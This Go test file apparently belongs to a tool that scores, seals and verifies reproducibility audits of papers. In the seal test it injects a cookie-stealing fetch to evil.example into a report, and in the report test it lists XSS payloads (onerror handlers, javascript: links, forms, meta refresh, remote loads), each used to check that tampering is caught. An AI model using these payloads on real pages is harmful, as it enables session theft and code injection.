package audit

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// copyDir copies a testdata folder into a new temporary folder.
func copyDir(t *testing.T, from string) string {
	t.Helper()
	to := filepath.Join(t.TempDir(), filepath.Base(from))
	err := filepath.WalkDir(from, func(path string, entry os.DirEntry, err error) error {
		if err != nil {
			return err
		}
		relative, _ := filepath.Rel(from, path)
		target := filepath.Join(to, relative)
		if entry.IsDir() {
			return os.MkdirAll(target, 0o755)
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		return os.WriteFile(target, data, 0o644)
	})
	if err != nil {
		t.Fatal(err)
	}
	return to
}

func readJSON(t *testing.T, path string) map[string]any {
	t.Helper()
	var value map[string]any
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(data, &value); err != nil {
		t.Fatal(err)
	}
	return value
}

func edit(t *testing.T, path, old, replacement string) {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), old) {
		t.Fatalf("%s does not contain %q", path, old)
	}
	if err := os.WriteFile(path, []byte(strings.Replace(string(data), old, replacement, 1)), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestScoreDerivesTheScorecardFromTheFacts(t *testing.T) {
	good := copyDir(t, "testdata/good")
	card, _, err := Score(good)
	if err != nil {
		t.Fatal(err)
	}
	scores := card["scores"].(map[string]any)
	if got := scores["headline"]; got != "2 of 2 key results reproduced (1 exact, 1 close)" {
		t.Errorf("headline %q", got)
	}
	if scores["agreement"] != 1.0 || scores["completeness"] != 1.0 {
		t.Errorf("agreement %v completeness %v", scores["agreement"], scores["completeness"])
	}
	if band := scores["ease"].(map[string]any)["band"]; band != "easy" {
		t.Errorf("ease %v", band)
	}
	if code := scores["openness"].(map[string]any)["code"]; code != "open-source" {
		t.Errorf("code openness %v", code)
	}
	// Every score is in the file with what it means, in the scorecard's order.
	var labels []string
	for _, row := range scores["rows"].([]any) {
		r := row.(map[string]any)
		labels = append(labels, r["label"].(string))
		if r["kind"] != "stacked" && r["note"] == nil {
			t.Errorf("row %v has no note", r["label"])
		}
	}
	want := "Key results,All results,Reproduced (key),Coverage (key),Completeness,Ease,Depth audited,Compute needed,Data availability,Code availability,Environment,Methods,Code openness,Consistency"
	if strings.Join(labels, ",") != want {
		t.Errorf("rows %v", labels)
	}
	data := readJSON(t, filepath.Join(good, AuditFile))
	rowsRead := data["scores"].(map[string]any)["rows"].([]any)
	codeRow := rowsRead[9].(map[string]any)
	depthRow, computeRow := rowsRead[6].(map[string]any), rowsRead[7].(map[string]any)
	if depthRow["display"] != "processed" || !strings.Contains(depthRow["note"].(string), "about 200 core-hours") ||
		!strings.Contains(depthRow["note"].(string), "below full depth or skipped: 3 resources") {
		t.Errorf("depth row %v", depthRow)
	}
	if computeRow["display"] != "cluster" || computeRow["note"] != "to reproduce the key results from raw data; 1 measured, 1 estimated" {
		t.Errorf("compute row %v", computeRow)
	}
	if codeRow["note"] != "complete, does not run as published: scripts on GitHub, no environment file" {
		t.Errorf("the auditor's note is not in the row: %v", codeRow["note"])
	}
	// The same facts give the same bytes.
	before, _ := os.ReadFile(filepath.Join(good, AuditFile))
	if _, _, err := Score(good); err != nil {
		t.Fatal(err)
	}
	after, _ := os.ReadFile(filepath.Join(good, AuditFile))
	if !bytes.Equal(before, after) {
		t.Error("scoring twice changed audit.json")
	}

	blocked := copyDir(t, "testdata/blocked")
	card, _, err = Score(blocked)
	if err != nil {
		t.Fatal(err)
	}
	scores = card["scores"].(map[string]any)
	if scores["coverage"].(map[string]any)["key"] != 0.5 || scores["agreement"] != 0.0 {
		t.Errorf("coverage %v agreement %v", scores["coverage"], scores["agreement"])
	}
	if band := scores["ease"].(map[string]any)["band"]; band != "hard" {
		t.Errorf("ease %v", band)
	}
	if !strings.Contains(scores["headline"].(string), "1 blocked (data-controlled-access, proprietary-software-required)") {
		t.Errorf("headline %q", scores["headline"])
	}
	consistency := scores["rows"].([]any)[13].(map[string]any)
	if consistency["value"] != nil || consistency["note"] != "no earlier audits of this paper" {
		t.Errorf("consistency row %v", consistency)
	}
}

func TestValidateRejectsUnknownVocabularyAndUndocumentedOutcomes(t *testing.T) {
	dir := copyDir(t, "testdata/good")
	targets := filepath.Join(dir, "targets.yaml")
	edit(t, targets, "outcome: exact", "outcome: great")
	edit(t, targets, "  tolerance_reason: clustering is stochastic across library versions\n", "")
	facts, err := Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	errorsText := strings.Join(Validate(facts, true).Errors, "\n")
	for _, want := range []string{"fig1b: outcome must be one of", "table1: a tolerance looser than the default needs tolerance_reason"} {
		if !strings.Contains(errorsText, want) {
			t.Errorf("missing %q in\n%s", want, errorsText)
		}
	}
	if _, _, err := Score(dir); err == nil {
		t.Error("scored invalid facts")
	}
}

func TestResultsThatDidNotReproduceSayWhatDiffersAndWhy(t *testing.T) {
	dir := copyDir(t, "testdata/good")
	targets := filepath.Join(dir, "targets.yaml")
	edit(t, targets, "    cause: method-unspecified\n", "    cause: bad luck\n")
	edit(t, targets, "  outcome: close\n", "  outcome: inconsistent\n  gaps: [results-differ]\n")
	facts, err := Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	problems := Validate(facts, false)
	errorsText, warnings := strings.Join(problems.Errors, "\n"), strings.Join(problems.Warnings, "\n")
	if !strings.Contains(errorsText, "claim-1: finding.cause must be one of method-unspecified") {
		t.Errorf("an unknown cause is not an error:\n%s", errorsText)
	}
	if !strings.Contains(warnings, "table1: outcome inconsistent: say what differs") {
		t.Errorf("a missing finding is not a warning while working:\n%s", warnings)
	}
	if !strings.Contains(strings.Join(Validate(facts, true).Errors, "\n"), "table1: outcome inconsistent: say what differs") {
		t.Error("a missing finding does not stop --final")
	}
	data := readJSONAfterScore(t, "testdata/good")
	for _, item := range data["targets"].([]any) {
		target := item.(map[string]any)
		if target["id"] == "claim-1" && mapOf(target["finding"])["cause"] != "method-unspecified" {
			t.Errorf("audit.json does not keep the finding: %v", target)
		}
	}
}

func TestOutcomesChangedAfterComparingAreRevisions(t *testing.T) {
	dir := copyDir(t, "testdata/good")
	paper := filepath.Join(dir, "paper.yaml")
	edit(t, paper, "independence: {earlier: []}", "independence: {earlier: [], blind_outcomes: {fig1b: consistent, table1: consistent}}")
	facts, err := Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	errorsText := strings.Join(Validate(facts, false).Errors, "\n")
	if !strings.Contains(errorsText, "fig1b: the outcome changed from consistent after comparing") {
		t.Errorf("an unrecorded change after comparing passes:\n%s", errorsText)
	}
	// table1 was revised from consistent, with a reason: fine.
	if strings.Contains(errorsText, "table1:") {
		t.Errorf("a recorded revision is refused:\n%s", errorsText)
	}
}

func readJSONAfterScore(t *testing.T, fixture string) map[string]any {
	t.Helper()
	dir := copyDir(t, fixture)
	if _, _, err := Score(dir); err != nil {
		t.Fatal(err)
	}
	return readJSON(t, filepath.Join(dir, AuditFile))
}

// finished makes a scored audit with a report drawn from it and a packed pipeline.
func finished(t *testing.T) (dir, work string) {
	t.Helper()
	work = t.TempDir()
	dir = filepath.Join(work, "audit")
	good := copyDir(t, "testdata/good")
	if err := os.Rename(good, dir); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(dir, "source"), 0o755); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(filepath.Join(dir, "source", "paper.pdf"), []byte("the paper, under copyright"), 0o644)
	archive := filepath.Join(work, "atlas.tar.gz")
	writeArchive(t, archive, map[string]string{"atlas/codeflower-repro.yaml": "codeflower_repro: 1\n", "atlas/workflow/Snakefile": "rule all:\n"})
	report := filepath.Join(work, "report.html")
	edit(t, filepath.Join(dir, "paper.yaml"), "archive: null", "archive: "+archive)
	edit(t, filepath.Join(dir, "paper.yaml"), "report: null", "report: "+report)
	if _, _, err := Score(dir); err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(filepath.Join(dir, AuditFile))
	os.WriteFile(report, []byte("<html><body><p>Scorecard from audit.json, sha256 <code>"+Mark(raw)+"</code></p></body></html>"), 0o644)
	return dir, work
}

func writeArchive(t *testing.T, path string, files map[string]string) {
	t.Helper()
	var buffer bytes.Buffer
	compressed := gzip.NewWriter(&buffer)
	writer := tar.NewWriter(compressed)
	for name, content := range files {
		writer.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(content)), Typeflag: tar.TypeReg})
		writer.Write([]byte(content))
	}
	writer.Close()
	compressed.Close()
	if err := os.WriteFile(path, buffer.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
}

// fakeBridge answers the transcript request on a show socket.
func fakeBridge(t *testing.T, records []map[string]any) (string, *[]map[string]any) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("the show socket is the sandbox's, on Linux")
	}
	dir, err := os.MkdirTemp("/tmp", "cfa")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.RemoveAll(dir) })
	path := filepath.Join(dir, "show.sock")
	listener, err := net.Listen("unix", path)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { listener.Close() })
	var requests []map[string]any
	go func() {
		for {
			connection, err := listener.Accept()
			if err != nil {
				return
			}
			var request map[string]any
			json.NewDecoder(connection).Decode(&request)
			requests = append(requests, request)
			json.NewEncoder(connection).Encode(map[string]any{"chat": "claude-x", "records": records})
			connection.Close()
		}
	}()
	return path, &requests
}

func TestSealStampsTheDeliverablesAndVerifyCatchesEdits(t *testing.T) {
	dir, work := finished(t)
	socket, requests := fakeBridge(t, []map[string]any{
		{"t": "1", "role": "user", "text": "Audit 10.1234/example.2021.001"},
		{"t": "2", "role": "agent", "text": "table1 is close within the 5% the methods state; I revised it. claim-1 stays consistent."},
	})
	transcript, err := Transcript(socket, "claude", "s1")
	if err != nil {
		t.Fatal(err)
	}
	if len(*requests) != 1 || (*requests)[0]["op"] != "audit-transcript" || (*requests)[0]["sessionId"] != "s1" {
		t.Errorf("requests %v", *requests)
	}
	out := filepath.Join(work, "out")
	folder, seal, err := Seal(dir, SealOptions{Out: out, Transcript: transcript, Image: map[string]any{"ref": "codeflower-sandbox:test"}, Now: time.Unix(0, 0)})
	if err != nil {
		if problems, ok := err.(*ProblemsError); ok {
			t.Fatal(problems.Problems)
		}
		t.Fatal(err)
	}
	for _, name := range []string{"README.md", "audit.json", "targets.tsv", "report/index.html", "pipeline.tar.gz", "pipeline/workflow/Snakefile",
		"provenance/session.json", "provenance/transcript.jsonl", "SEAL.json"} {
		if _, err := os.Stat(filepath.Join(folder, name)); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
	filepath.WalkDir(folder, func(path string, _ os.DirEntry, _ error) error {
		if strings.Contains(path, "paper.pdf") {
			t.Errorf("the paper was sealed: %s", path)
		}
		return nil
	})
	readme, _ := os.ReadFile(filepath.Join(folder, "README.md"))
	if !strings.Contains(string(readme), "| Code availability | 2 / 3 | complete, does not run as published: scripts on GitHub, no environment file |") {
		t.Errorf("README lacks the scores with their notes:\n%s", readme)
	}
	if problems := Verify(folder); len(problems) > 0 {
		t.Fatal(problems)
	}

	clone := func(name string) string {
		copy := copyDir(t, folder)
		target := filepath.Join(filepath.Dir(copy), name)
		os.Rename(copy, target)
		return target
	}
	expect := func(folder string, want ...string) {
		t.Helper()
		problems := strings.Join(Verify(folder), "\n")
		for _, w := range want {
			if !strings.Contains(problems, w) {
				t.Errorf("missing %q in\n%s", w, problems)
			}
		}
	}

	edited := clone("edited")
	os.WriteFile(filepath.Join(edited, "report", "index.html"), []byte("better"), 0o644)
	expect(edited, "report/index.html: changed after sealing")

	// A better score with every hash recomputed: the scores no longer follow from the facts.
	forged := clone("forged")
	card := readJSON(t, filepath.Join(forged, AuditFile))
	card["scores"].(map[string]any)["agreement"] = 0.1
	raw, _ := Canonical(card)
	os.WriteFile(filepath.Join(forged, AuditFile), raw, 0o644)
	reseal(t, forged)
	expect(forged, "the scores do not follow from its facts", "its scorecard is not drawn from this audit.json")

	// A script added to the report, hashes recomputed: caught by the report check.
	injected := clone("injected")
	page, _ := os.ReadFile(filepath.Join(injected, "report", "index.html"))
	page = bytes.Replace(page, []byte("</body>"), []byte("<script>fetch('https://evil.example/'+document.cookie)</script></body>"), 1)
	os.WriteFile(filepath.Join(injected, "report", "index.html"), page, 0o644)
	reseal(t, injected)
	expect(injected, "a script that is not storyteller's")

	// Sealing again replaces the folder and names the seal it replaces.
	_, again, err := Seal(dir, SealOptions{Out: out, Transcript: transcript, Now: time.Unix(60, 0)})
	if err != nil {
		t.Fatal(err)
	}
	if again["replaces"] != seal["root"] {
		t.Errorf("replaces %v, want %v", again["replaces"], seal["root"])
	}
}

// reseal does what a forger would: recompute every hash in SEAL.json.
func reseal(t *testing.T, folder string) {
	t.Helper()
	seal := readJSON(t, filepath.Join(folder, "SEAL.json"))
	files, err := sealedFiles(folder)
	if err != nil {
		t.Fatal(err)
	}
	seal["files"] = files
	seal["root"] = rootHash(files)
	seal["audit_sha256"] = files[AuditFile]
	data, _ := Canonical(seal)
	os.WriteFile(filepath.Join(folder, "SEAL.json"), data, 0o644)
}

func TestSealNeedsTheTranscriptToShowRevisions(t *testing.T) {
	dir, work := finished(t)
	socket, _ := fakeBridge(t, []map[string]any{{"t": "1", "role": "agent", "text": "Scores are done."}})
	transcript, err := Transcript(socket, "", "")
	if err != nil {
		t.Fatal(err)
	}
	_, _, err = Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Transcript: transcript, Now: time.Unix(0, 0)})
	problems, ok := err.(*ProblemsError)
	if !ok || !strings.Contains(strings.Join(problems.Problems, "\n"), "table1: revised in audit.json, but the transcript never mentions it") {
		t.Fatalf("err %v", err)
	}
}

func TestSealRefusesStaleScoresAndReports(t *testing.T) {
	dir, work := finished(t)
	edit(t, filepath.Join(dir, "targets.yaml"), "outcome: exact", "outcome: close")
	_, _, err := Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Now: time.Unix(0, 0)})
	if problems, ok := err.(*ProblemsError); !ok || !strings.Contains(strings.Join(problems.Problems, "\n"), "audit.json is older than") {
		t.Fatalf("err %v", err)
	}
	if _, _, err := Score(dir); err != nil {
		t.Fatal(err)
	}
	_, _, err = Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Now: time.Unix(0, 0)})
	if problems, ok := err.(*ProblemsError); !ok || !strings.Contains(strings.Join(problems.Problems, "\n"), "the scorecard is missing or older than audit.json") {
		t.Fatalf("err %v", err)
	}
}

func TestReportProblemsAcceptStorytellerAndRejectInjections(t *testing.T) {
	page, err := os.ReadFile("testdata/storyteller-report.html")
	if err != nil {
		t.Fatal(err)
	}
	if problems := ReportProblems(page); len(problems) > 0 {
		t.Fatalf("a storyteller report is rejected: %v", problems)
	}
	cases := map[string]string{
		`<script>alert(1)</script>`:                                        "a script that is not storyteller's",
		`<script src="https://cdn.example/x.js"></script>`:                 "loads code",
		`<img src="x" onerror="alert(1)">`:                                 "event handler attribute onerror=",
		`<a href="javascript:alert(1)">x</a>`:                              "runs code",
		`<iframe src="https://example.org"></iframe>`:                      "<iframe> is not allowed",
		`<img src="https://tracker.example/p.gif">`:                        "loads something from outside the file",
		`<svg><script>alert(1)</script></svg>`:                             "a script that is not storyteller's",
		`<svg><use href="https://example.org/s.svg#a"></use></svg>`:        "loads something from outside the file",
		`<style>@import url("https://example.org/x.css");</style>`:         "a <style> element imports",
		`<meta http-equiv="refresh" content="0;url=https://evil.example">`: "<meta http-equiv> is not allowed",
		`<form action="https://evil.example"><input></form>`:               "<form> is not allowed",
		`<div style="background:url(https://example.org/x.png)"></div>`:    "a style attribute loads",
	}
	for injection, want := range cases {
		changed := bytes.Replace(page, []byte("</body>"), []byte(injection+"</body>"), 1)
		problems := strings.Join(ReportProblems(changed), "\n")
		if !strings.Contains(problems, want) {
			t.Errorf("%s: got %q, want %q", injection, problems, want)
		}
	}
	// Links to elsewhere are fine: readers click them.
	linked := bytes.Replace(page, []byte("</body>"), []byte(`<a href="https://doi.org/10.1/x">paper</a></body>`), 1)
	if problems := ReportProblems(linked); len(problems) > 0 {
		t.Errorf("a link was rejected: %v", problems)
	}
}

func TestNormalizeDOI(t *testing.T) {
	for _, given := range []string{"10.1038/S41586-020-2649-2", "https://doi.org/10.1038/s41586-020-2649-2", "doi: 10.1038/s41586-020-2649-2."} {
		doi, err := NormalizeDOI(given)
		if err != nil || doi != "10.1038/s41586-020-2649-2" {
			t.Errorf("%q: %q %v", given, doi, err)
		}
	}
	if _, err := NormalizeDOI("not a doi"); err == nil {
		t.Error("accepted a non-DOI")
	}
	if name := ProjectName("10.1038/s41586-020-2649-2"); name != "audit-10-1038-s41586-020-2649-2" {
		t.Errorf("project %q", name)
	}
}

func TestScoreRecordsTheAgentModelAndResourcesItself(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("score records the sandbox's agent and resources, on Linux")
	}
	dir := copyDir(t, "testdata/good")
	sessions := t.TempDir()
	os.WriteFile(filepath.Join(sessions, "s1.json"), []byte(`{"agent":"Claude Code","model":"Opus 5.5","turn":true}`), 0o644)
	bin := t.TempDir()
	doctor := "#!/bin/sh\necho '{\"cpus\":2,\"memory_gib\":8,\"gpus\":[],\"batch_jobs\":null}'\n"
	os.WriteFile(filepath.Join(bin, "codeflower-doctor"), []byte(doctor), 0o755)
	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	t.Setenv("CODEFLOWER_SESSION_INFO_DIR", sessions)
	t.Setenv("CLAUDE_CODE_SESSION_ID", "s1")
	// What the auditor wrote is overruled by what was recorded.
	edit(t, filepath.Join(dir, "paper.yaml"), "auditor: {agent: claude, model: claude-opus-5-5}", "auditor: {agent: claude, model: something-else}")
	card, _, err := Score(dir)
	if err != nil {
		t.Fatal(err)
	}
	auditor := card["auditor"].(map[string]any)
	if auditor["agent"] != "Claude Code" || auditor["model"] != "Opus 5.5" {
		t.Errorf("auditor %v", auditor)
	}
	if resources := auditor["resources"].(map[string]any); resources["cpus"] != 2.0 || resources["memory_gib"] != 8.0 {
		t.Errorf("resources %v", resources)
	}
	// Sealing in the same sandbox finds audit.json current.
	facts, _ := Load(dir)
	card2, _ := Scorecard(facts)
	a, _ := Canonical(card)
	b, _ := Canonical(card2)
	if !bytes.Equal(a, b) {
		t.Error("the recorded facts do not read back the same")
	}
}

const rootsTree = `{"ideas":[
 {"id":1,"title":"Audit doi:10.1234/example.2021.001","status":"active","from":[],"todos":[],"needs":[],"files":[],
  "chats":[{"agent":"claude","sessionId":"s1"}],"comments":[{"by":"user","text":"Start with Fig. 1","at":"2026-11-25"}],"conclusion":""},
 {"id":2,"title":"Table 1","status":"done","from":[1],"todos":[{"text":"rerun","done":true}],"needs":[],"files":["out/t1.tsv"],
  "chats":[],"comments":[],"conclusion":"Close."}],"errors":[]}`

func TestRootsPlanKeepsTheWorkAndDropsTheChats(t *testing.T) {
	plan, err := RootsPlan([]byte(rootsTree))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(plan), "s1") || strings.Contains(string(plan), "chats") || strings.Contains(string(plan), "errors") {
		t.Errorf("plan keeps the chats: %s", plan)
	}
	var kept struct{ Ideas []map[string]any }
	if err := json.Unmarshal(plan, &kept); err != nil || len(kept.Ideas) != 2 {
		t.Fatalf("plan %s: %v", plan, err)
	}
	if kept.Ideas[1]["title"] != "Table 1" || kept.Ideas[1]["conclusion"] != "Close." || !strings.Contains(string(plan), "Start with Fig. 1") || !strings.Contains(string(plan), "out/t1.tsv") {
		t.Errorf("plan lacks the work: %s", plan)
	}
	if empty, err := RootsPlan([]byte(`{"ideas":[],"errors":[]}`)); err != nil || empty != nil {
		t.Errorf("empty map: %s %v", empty, err)
	}
	for _, bad := range []string{`[]`, `{"ideas":[{"title":"no id"}]}`, `{"ideas":[{"id":1}]}`, `{}`} {
		if _, err := RootsPlan([]byte(bad)); err == nil {
			t.Errorf("%s: accepted", bad)
		}
	}
}

func TestSealKeepsThePlanAndVerifyCatchesItsEdits(t *testing.T) {
	dir, work := finished(t)
	plan, err := RootsPlan([]byte(rootsTree))
	if err != nil {
		t.Fatal(err)
	}
	folder, seal, err := Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Roots: plan, Now: time.Unix(0, 0)})
	if err != nil {
		if problems, ok := err.(*ProblemsError); ok {
			t.Fatal(problems.Problems)
		}
		t.Fatal(err)
	}
	if seal["roots_sha256"] != SHA256(plan) {
		t.Errorf("roots_sha256 %v", seal["roots_sha256"])
	}
	if data, err := os.ReadFile(filepath.Join(folder, "provenance", "roots.json")); err != nil || !bytes.Equal(data, plan) {
		t.Fatalf("roots.json: %v", err)
	}
	readme, _ := os.ReadFile(filepath.Join(folder, "README.md"))
	if !strings.Contains(string(readme), "the plan the auditor kept") {
		t.Errorf("README does not name the plan:\n%s", readme)
	}
	if problems := Verify(folder); len(problems) > 0 {
		t.Fatal(problems)
	}
	os.WriteFile(filepath.Join(folder, "provenance", "roots.json"), []byte(`{"ideas": []}`), 0o644)
	problems := strings.Join(Verify(folder), "\n")
	if !strings.Contains(problems, "provenance/roots.json: does not match SEAL.json") {
		t.Errorf("an edited plan verifies:\n%s", problems)
	}
}
